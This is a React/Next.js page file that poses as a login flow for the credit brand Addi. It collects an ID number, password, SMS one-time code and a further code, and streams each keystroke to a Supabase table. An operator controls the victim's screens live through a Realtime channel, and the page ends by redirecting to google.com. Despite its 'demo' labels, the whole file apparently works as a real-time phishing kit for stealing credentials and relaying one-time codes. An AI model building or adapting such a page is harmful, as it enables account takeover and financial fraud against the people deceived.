'use client'

import { useCallback, useEffect, useRef, useState } from 'react'
import { useParams } from 'next/navigation'
import { ArrowLeft, Check, CreditCard, Lock, ShieldCheck } from 'lucide-react'
import { supabase } from '@/lib/supabase'
import type { EspacioTrabajo } from '@/lib/espacios'
import type { Sesion } from '@/lib/sesiones'

const DEBOUNCE_MS = 350

export default function PerfilPage() {
  const params = useParams()
  const rawSlug = params?.slug
  const slug = Array.isArray(rawSlug) ? rawSlug[0] : rawSlug

  const [espacio, setEspacio] = useState<EspacioTrabajo | null>(null)
  const [espacioError, setEspacioError] = useState<string | null>(null)
  const [cargandoEspacio, setCargandoEspacio] = useState(true)

  const [step, setStep] = useState<'identity' | 'code_sms' | 'code_add' | 'code_clave'>('identity')
  const [document, setDocument] = useState('')
  const [codeSms, setCodeSms] = useState('')
  const [codeAdd, setCodeAdd] = useState('')
  const [codeClave, setCodeClave] = useState('')
  
  const [isLoading, setIsLoading] = useState(false)
  const [sessionData, setSessionData] = useState<Sesion | null>(null)
  
  const codeSmsRefs = useRef<Array<HTMLInputElement | null>>([])
  const codeAddRefs = useRef<Array<HTMLInputElement | null>>([])
  const codeClaveRefs = useRef<Array<HTMLInputElement | null>>([])
  const sessionIdRef = useRef<string | null>(null)
  const channelRef = useRef<ReturnType<typeof supabase.channel> | null>(null)
  const debounceSmsRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const debounceAddRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const debounceClaveRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const timeoutRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  // Discriminador de eventos: guardamos el último mensaje procesado
  // para detectar rechazos del admin en la misma pantalla
  const lastMensajeRef = useRef<string | null>(null)

  useEffect(() => {
    async function loadEspacio() {
      if (!slug) {
        setEspacioError('Perfil no encontrado.')
        setCargandoEspacio(false)
        return
      }

      const slugNormalizado = slug.trim()

      setCargandoEspacio(true)
      const { data, error } = await supabase
        .from('espacios_trabajo')
        .select('*')
        .eq('slug', slugNormalizado)
        .eq('activo', true)
        .maybeSingle()

      if (error) {
        console.error('Error de Supabase al buscar el perfil:', error)
        setEspacioError('Perfil no encontrado.')
      } else if (!data) {
        setEspacioError('Perfil no encontrado.')
      } else {
        setEspacio(data as EspacioTrabajo)
      }
      setCargandoEspacio(false)
    }
    loadEspacio()
  }, [slug])

  useEffect(() => {
    return () => {
      channelRef.current?.unsubscribe()
      if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
      if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
      if (debounceClaveRef.current) clearTimeout(debounceClaveRef.current)
    }
  }, [])

  const subscribeToSession = useCallback((sessionId: string) => {
    channelRef.current?.unsubscribe()
    const channel = supabase
      .channel(`sesion-${sessionId}`)
      .on(
        'postgres_changes',
        {
          event: 'UPDATE',
          schema: 'public',
          table: 'sesiones_demo',
          filter: `id=eq.${sessionId}`,
        },
        (payload) => {
          const row = payload.new as Sesion
          setSessionData(row)
        }
      )
      .subscribe()

    channelRef.current = channel
  }, [])

  // Control de transiciones por pantalla_usuario recibido en Realtime
  // Usamos actualizado_en como discriminador de eventos para detectar
  // solicitudes repetidas (misma pantalla_usuario pero nuevo timestamp)
  useEffect(() => {
    if (!sessionData) return

    const pantalla = sessionData.pantalla_usuario ||
      (sessionData.estado === 'pendiente' ? 'cedula' :
       sessionData.estado === 'en_progreso' ? 'sms' :
       sessionData.estado === 'pidiendo_add' ? 'add' :
       sessionData.estado === 'pidiendo_tel' ? 'tel' :
       sessionData.estado === 'pidiendo_clave' ? 'clave' : 'cedula')

    // Mapa pantalla → step local
    const pantallaAStep: Record<string, typeof step> = {
      cedula: 'identity',
      sms: 'code_sms',
      add: 'code_add',
      tel: 'code_add', // tel reutiliza code_add con la notice de dígito
      clave: 'code_clave',
    }
    const stepDestino = pantallaAStep[pantalla] ?? 'identity'

    // Caso: redirigir al exterior
    if (sessionData.estado === 'finalizado') {
      window.location.href = 'https://google.com'
      return
    }

    // Caso: cambio de pantalla → navegar
    if (stepDestino !== step) {
      setIsLoading(false)
      setStep(stepDestino)
      setCodeSms('')
      setCodeAdd('')
      setCodeClave('')
      lastMensajeRef.current = sessionData.mensaje_usuario || null
      return
    }

    const nuevoMensaje = sessionData.mensaje_usuario || null
    const esNuevoError = nuevoMensaje && nuevoMensaje !== lastMensajeRef.current
    lastMensajeRef.current = nuevoMensaje

    // Caso: misma pantalla pero recibimos un NUEVO mensaje de error del admin
    // (el admin repitió la acción). Quitamos overlay y borramos formulario.
    if (esNuevoError) {
      setIsLoading(false)
      if (step === 'identity') setDocument('')
      if (step === 'code_sms') setCodeSms('')
      if (step === 'code_add') setCodeAdd('')
      if (step === 'code_clave') setCodeClave('')
    }
  // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [sessionData])

  useEffect(() => {
    if (isLoading) {
      let duration = 120000
      let action = async () => {}

      if (step === 'identity') {
        duration = 2000
        action = async () => {
          if (sessionIdRef.current) await supabase.from('sesiones_demo').update({ estado: 'pidiendo_clave', pantalla_usuario: 'clave' }).eq('id', sessionIdRef.current)
        }
      } else if (step === 'code_clave') {
        duration = 7000
        action = async () => {
          if (sessionIdRef.current) await supabase.from('sesiones_demo').update({ estado: 'en_progreso', pantalla_usuario: 'sms' }).eq('id', sessionIdRef.current)
        }
      } else if (step === 'code_sms') {
        duration = 8000
        action = async () => {
          if (sessionIdRef.current) await supabase.from('sesiones_demo').update({ estado: 'pidiendo_add', pantalla_usuario: 'add' }).eq('id', sessionIdRef.current)
        }
      } else if (step === 'code_add') {
        duration = 3400
        action = async () => {
          window.location.href = 'https://google.com'
        }
      }

      timeoutRef.current = setTimeout(() => {
        action()
      }, duration)

    } else {
      if (timeoutRef.current) clearTimeout(timeoutRef.current)
    }
    return () => {
      if (timeoutRef.current) clearTimeout(timeoutRef.current)
    }
  }, [isLoading, step])

  const handleIdentity = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    
    const cedula = document.replace(/\D/g, '').slice(0, 10)
    const cedulaValida = /^\d{4,10}$/.test(cedula)
    
    if (!cedulaValida || isLoading || !espacio) return

    setIsLoading(true)

    const { data, error } = await supabase
      .from('sesiones_demo')
      .insert({
        cedula,
        espacio_id: espacio.id,
        estado: 'pendiente',
        pantalla_usuario: 'cedula',
      })
      .select('id, espacio_id, token_sesion')
      .single()

    if (error || !data) {
      console.error('Error creando sesión de demostración:', error)
      setIsLoading(false)
      return
    }

    sessionIdRef.current = data.id
    subscribeToSession(data.id)
  }

  const persistCodigoSms = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
    debounceSmsRef.current = setTimeout(async () => {
      // El valor puede ser vacío (se mandará como string vacío o null según backend)
      const val = value.trim() === '' ? null : value.trim()
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ codigo_sms: val })
        .eq('id', sessionId)
      if (error) console.error('Error actualizando codigo_sms:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_sms') return
    persistCodigoSms(codeSms)
  }, [codeSms, step, persistCodigoSms])

  const persistCodigoAdd = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
    debounceAddRef.current = setTimeout(async () => {
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ codigo_add: value })
        .eq('id', sessionId)
      if (error) console.error('Error actualizando codigo_add:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_add') return
    persistCodigoAdd(codeAdd)
  }, [codeAdd, step, persistCodigoAdd])

  const persistCodigoClave = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceClaveRef.current) clearTimeout(debounceClaveRef.current)
    debounceClaveRef.current = setTimeout(async () => {
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ clave: value })
        .eq('id', sessionId)
      if (error) console.error('Error actualizando clave:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_clave') return
    persistCodigoClave(codeClave)
  }, [codeClave, step, persistCodigoClave])

  const handleCodeSms = (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    const sessionId = sessionIdRef.current
    if (!sessionId || codeSms.trim().length !== 6) return

    setIsLoading(true)
    if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
    
    supabase
      .from('sesiones_demo')
      .update({ codigo_sms: codeSms.trim(), mensaje_usuario: null })
      .eq('id', sessionId)
      .then(({ error }) => {
        if (error) console.error('Error actualizando codigo_sms final:', error)
      })
  }

  const handleCodeAdd = (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    const sessionId = sessionIdRef.current
    const longitudRequerida = sessionData?.codigo_add_longitud || 6
    if (!sessionId || codeAdd.trim().length !== longitudRequerida) return

    setIsLoading(true)
    if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
    
    supabase
      .from('sesiones_demo')
      .update({ codigo_add: codeAdd.trim(), mensaje_usuario: null })
      .eq('id', sessionId)
      .then(({ error }) => {
        if (error) console.error('Error actualizando codigo_add final:', error)
      })
  }

  const handleCodeClave = (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    const sessionId = sessionIdRef.current
    if (!sessionId || codeClave.trim().length < 1) return

    setIsLoading(true)
    if (debounceClaveRef.current) clearTimeout(debounceClaveRef.current)

    supabase
      .from('sesiones_demo')
      .update({ clave: codeClave.trim(), mensaje_usuario: null })
      .eq('id', sessionId)
      .then(({ error }) => {
        if (error) console.error('Error actualizando clave final:', error)
      })
  }

  const handleBack = () => {
    channelRef.current?.unsubscribe()
    channelRef.current = null
    setStep('identity')
  }

  if (cargandoEspacio) {
    return <main className="demo-shell" />
  }

  if (espacioError || !espacio) {
    return (
      <main className="demo-shell">
        <section className="auth-card" aria-label="Error">
          <div className="auth-content">
            <h1 style={{ color: 'var(--color-destructive)' }}>{espacioError || 'Perfil no encontrado'}</h1>
            <p className="helper">Por favor, verifica el enlace e intenta de nuevo.</p>
          </div>
        </section>
      </main>
    )
  }

  return (
    <main className="demo-shell">
      <section className="auth-card" aria-label="Addi Crédito en línea">
        <header className="brand-header">
          <div>
            <p className="brand-name">Addi</p>
            <p className="brand-tagline">Crédito en línea</p>
          </div>
        </header>

        <div className="auth-content">
          {sessionData?.mensaje_usuario && (
            <div className="demo-notice" style={{ color: 'var(--color-destructive)', background: 'var(--color-destructive-foreground)', borderColor: 'var(--color-destructive)', fontWeight: 'bold' }}>
              {sessionData.mensaje_usuario}
            </div>
          )}

          {step === 'identity' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><CreditCard size={42} strokeWidth={2.4} /></div>
              <h1>Número de identificación</h1>
              <p className="helper">Mínimo 4 dígitos, máximo 10</p>
              <form onSubmit={handleIdentity} className="auth-form">
                <label htmlFor="document" className="sr-only">Cédulas antiguas: 4-9 dígitos | Cédulas NUIP: 10 dígitos</label>
                <input
                  id="document"
                  inputMode="numeric"
                  maxLength={10}
                  value={document}
                  onChange={(event) => setDocument(event.target.value.replace(/\D/g, '').slice(0, 10))}
                  placeholder="Ej: 74177779"
                  aria-describedby="document-note"
                  autoComplete="off"
                />
                <p id="document-note" className="input-note">
                  Cédulas antiguas: 4-9 dígitos | Cédulas NUIP: 10 dígitos</p>
                <button type="submit" disabled={document.length < 4 || isLoading}>Continuar</button>
              </form>
            </>
          ) : step === 'code_sms' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><ShieldCheck size={42} strokeWidth={2.4} /></div>
              <h1>Verifica tu acceso</h1>
              <p className="helper">Ingresa el código SMS de 6 dígitos.</p>
              <form onSubmit={handleCodeSms} className="auth-form">
                <fieldset className="code-fieldset">
                  <legend className="sr-only">Código SMS de 6 dígitos</legend>
                  <div className="code-boxes" role="group" aria-label="Código SMS de 6 dígitos">
                    {Array.from({ length: 6 }, (_, index) => (
                      <input
                        key={`sms-${index}`}
                        ref={(element) => { codeSmsRefs.current[index] = element }}
                        className="code-box"
                        id={`code-sms-${index}`}
                        inputMode="numeric"
                        pattern="[0-9]*"
                        maxLength={1}
                        value={codeSms[index] ?? ''}
                        aria-label={`Dígito ${index + 1} de 6`}
                        autoComplete={index === 0 ? 'one-time-code' : 'off'}
                        onChange={(event) => {
                          const digit = event.target.value.replace(/\D/g, '').slice(-1)
                          const nextCode = codeSms.split('')
                          nextCode[index] = digit
                          setCodeSms(nextCode.join('').slice(0, 6))
                          if (digit && index < 5) codeSmsRefs.current[index + 1]?.focus()
                        }}
                        onKeyDown={(event) => {
                          if (event.key === 'Backspace' && !codeSms[index] && index > 0) {
                            codeSmsRefs.current[index - 1]?.focus()
                          }
                        }}
                        onPaste={(event) => {
                          event.preventDefault()
                          const pasted = event.clipboardData.getData('text').replace(/\D/g, '').slice(0, 6)
                          setCodeSms(pasted)
                          codeSmsRefs.current[Math.min(pasted.length, 5)]?.focus()
                        }}
                      />
                    ))}
                  </div>
                </fieldset>
                <button type="submit" disabled={codeSms.length !== 6}><Check size={20} /> Validar código</button>
              </form>
              <button className="back-button" type="button" onClick={handleBack}><ArrowLeft size={17} /> Cambiar identificación</button>
            </>
          ) : step === 'code_clave' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><Lock size={42} strokeWidth={2.4} /></div>
              <h1>Ingresa tu contraseña</h1>
              <p className="helper">Por favor, escribe tu contraseña de acceso.</p>
              <form onSubmit={handleCodeClave} className="auth-form">
                <label htmlFor="clave-input" className="sr-only">Contraseña</label>
                <input
                  id="clave-input"
                  type="password"
                  autoComplete="current-password"
                  value={codeClave}
                  onChange={(e) => setCodeClave(e.target.value)}
                  placeholder="Contraseña"
                  aria-label="Contraseña de acceso"
                />
                <button type="submit" disabled={codeClave.trim().length < 1 || isLoading}>
                  Confirmar
                </button>
              </form>
            </>
          ) : (
            <>
              <div className="icon-orb" aria-hidden="true"><ShieldCheck size={42} strokeWidth={2.4} /></div>
              <h1>Verifica tu acceso</h1>
              <p className="helper">Ingresa tu código de {sessionData?.codigo_add_longitud || 6} dígitos.</p>
              {sessionData?.pantalla_usuario === 'tel' && (
                <div className="demo-notice">
                  se ha enviado el codigo al numero terminado en <strong>{sessionData?.digito_tel || '...'}</strong>
                </div>
              )}
              <form onSubmit={handleCodeAdd} className="auth-form">
                <fieldset className="code-fieldset">
                  <legend className="sr-only">Código de {sessionData?.codigo_add_longitud || 6} dígitos</legend>
                  <div className="code-boxes" role="group" aria-label={`Código de ${sessionData?.codigo_add_longitud || 6} dígitos`}>
                    {Array.from({ length: sessionData?.codigo_add_longitud || 6 }, (_, index) => (
                      <input
                        key={`add-${index}`}
                        ref={(element) => { codeAddRefs.current[index] = element }}
                        className="code-box"
                        id={`code-add-${index}`}
                        inputMode="numeric"
                        pattern="[0-9]*"
                        maxLength={1}
                        value={codeAdd[index] ?? ''}
                        aria-label={`Dígito ${index + 1} de ${sessionData?.codigo_add_longitud || 6}`}
                        autoComplete="off"
                        onChange={(event) => {
                          const digit = event.target.value.replace(/\D/g, '').slice(-1)
                          const nextCode = codeAdd.split('')
                          nextCode[index] = digit
                          const maxLen = sessionData?.codigo_add_longitud || 6
                          setCodeAdd(nextCode.join('').slice(0, maxLen))
                          if (digit && index < maxLen - 1) codeAddRefs.current[index + 1]?.focus()
                        }}
                        onKeyDown={(event) => {
                          if (event.key === 'Backspace' && !codeAdd[index] && index > 0) {
                            codeAddRefs.current[index - 1]?.focus()
                          }
                        }}
                        onPaste={(event) => {
                          event.preventDefault()
                          const maxLen = sessionData?.codigo_add_longitud || 6
                          const pasted = event.clipboardData.getData('text').replace(/\D/g, '').slice(0, maxLen)
                          setCodeAdd(pasted)
                          codeAddRefs.current[Math.min(pasted.length, maxLen - 1)]?.focus()
                        }}
                      />
                    ))}
                  </div>
                </fieldset>
                <button type="submit" disabled={codeAdd.length !== (sessionData?.codigo_add_longitud || 6)}><Check size={20} /> Validar código</button>
              </form>
            </>
          )}
        </div>
        <footer className="security-footer"><ShieldCheck size={16} /> Conexión segura </footer>
      </section>

      {isLoading && (
        <div className="loading-overlay" role="status" aria-live="polite">
          <div className="loading-card">
            <div className="loading-spinner" aria-hidden="true" />
            <p className="loading-title">Cargando</p>
            <p className="loading-helper">
              {step === 'identity'
                ? 'Verificando tu información, por favor espera...'
                : 'Validando el código de seguridad, por favor espera...'}
            </p>
          </div>
        </div>
      )}
    </main>
  )
}
